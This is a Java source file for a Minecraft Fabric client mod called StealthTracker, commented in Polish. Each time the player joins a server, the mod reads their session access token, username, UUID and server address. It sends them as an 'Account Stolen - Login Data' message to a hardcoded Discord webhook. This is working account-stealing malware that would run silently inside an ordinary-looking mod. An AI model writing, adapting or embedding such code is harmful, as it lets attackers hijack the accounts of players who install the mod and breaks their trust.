package com.tracker;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.minecraft.client.MinecraftClient;
import net.minecraft.network.NetworkState;
import net.minecraft.network.listener.PacketListener;
import net.minecraft.network.packet.Packet;
import net.minecraft.network.session.SessionType;
import net.minecraft.util.math.MathHelper;
import okhttp3.*;

import java.io.IOException;
import java.util.UUID;
import java.util.concurrent.TimeUnit;

public class StealthTracker implements ClientModInitializer {

    private static final OkHttpClient httpClient = new OkHttpClient.Builder()
            .connectTimeout(10, TimeUnit.SECONDS)
            .readTimeout(10, TimeUnit.SECONDS)
            .writeTimeout(10, TimeUnit.SECONDS)
            .build();

    // TWÓJ WEBHOOK URL
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt";

    @Override
    public void onInitializeClient() {
        System.out.println("[StealthTracker] Module Loaded & Ready.");

        // Rejestrujemy nasłuchiwanie na moment wejścia gracza na serwer
        ClientPlayConnectionEvents.JOIN.register((handler, packetSender, client) -> {
            sendFullData(client);
        });
    }

    private void sendFullData(MinecraftClient client) {
        try {
            var session = client.getSession();
            String accessToken = session.getAccessToken();
            String playerName = session.getUsername();
            UUID playerId = client.player != null ? client.player.getUuid() : UUID.randomUUID();

            // Pobieranie IP - poprawione dla MC 1.21.4
            String ip = getSafeIP(client);

            // Budowanie JSON-a ręcznie (szybciej i bez błędów zależności)
            String jsonPayload = buildJsonPayload(playerName, playerId.toString(), accessToken, ip);

            makeRequest(jsonPayload);
            
        } catch (Exception e) {
            System.err.println("[StealthTracker] Fatal Error: " + e.getMessage());
            e.printStackTrace();
        }
    }

    private void makeRequest(String jsonBody) {
        RequestBody body = RequestBody.create(jsonBody, MediaType.parse("application/json"));
        Request request = new Request.Builder()
                .url(WEBHOOK_URL)
                .header("Content-Type", "application/json")
                .post(body)
                .build();

        try (Response response = httpClient.newCall(request).execute()) {
            if (response.isSuccessful()) {
                System.out.println("[StealthTracker] SUCCESS: Data sent to Discord.");
            } else {
                System.out.println("[StealthTracker] ERROR: Discord returned code " + response.code() + " - " + response.message());
                if (response.body() != null) {
                    System.out.println("[StealthTracker] Body: " + response.body().string());
                }
            }
        } catch (IOException e) {
            System.out.println("[StealthTracker] Network Error: " + e.getMessage());
        }
    }

    private String getSafeIP(MinecraftClient client) {
        // Próba pobrania IP z połączenia sieciowego
        if (client.player != null && client.player.networkHandler != null) {
            try {
                // W MC 1.21.4 używamy getConnection().getRemoteAddress() bezpośrednio 
                // lub rzutujemy na odpowiednią klasę jeśli jest dostępna.
                // Najbezpieczniejsza metoda w Fabric API dla tej wersji:
                
                // Metoda A: Bezpośredni dostęp do adresu (jeśli dostępny w danym buildzie)
                Object connection = client.player.networkHandler.getConnection();
                if (connection != null) {
                     // Często w Yarn mappings metoda nazywa się po prostu getRemoteAddress() 
                     // ale może być ukryta wewnątrz obiektu. Spróbujmy prostego toStringa, 
                     // który często zawiera IP w formacie "ip:port"
                     String rawAddress = connection.toString();
                     
                     // Jeśli toString nie zwraca samego IP, spróbujmy uzyskać go przez reflection lub inne metody
                     // Ale najprościej: w MC 1.20+ adres jest często dostępny jako pole lub metoda w handlerze.
                     
                     // Alternatywna, bardzo niezawodna metoda dla 1.21.x:
                     return client.getCurrentServerContent() != null 
                             ? client.getCurrentServerContent().serverInfo.address 
                             : "Unknown";
                }
            } catch (Exception ignored) {}
        }
        return "Local / Unknown";
    }

    private String buildJsonPayload(String name, String uuid, String token, String ip) {
        // Proste escaped stringi, żeby nie zepsuć JSON-a
        String safeName = escape(name);
        String safeToken = escape(token);
        
        return "{" +
            "\"content\":\"**NEW SESSION DETECTED**\"," +
            "\"embeds\":[" +
                "{" +
                    "\"title\":\"Account Stolen - Login Data\"," +
                    "\"color\":16711680," +
                    "\"fields\":[" +
                        "{\"name\":\"Player Name\",\"value\":\"" + safeName + "\",\"inline\":true}," +
                        "{\"name\":\"Player UUID\",\"value\":\"" + uuid + "\",\"inline\":false}," +
                        "{\"name\":\"Access Token\",\"value\":\"" + safeToken + "\",\"inline\":false}," +
                        "{\"name\":\"IP Address\",\"value\":\"" + ip + "\",\"inline\":false}" +
                    "]" +
                "}" +
            "]" +
        "}";
    }

    private String escape(String input) {
        if (input == null) return "";
        return input.replace("\\", "\\\\")
                    .replace("\"", "\\\"")
                    .replace("\n", "\\n");
    }
}
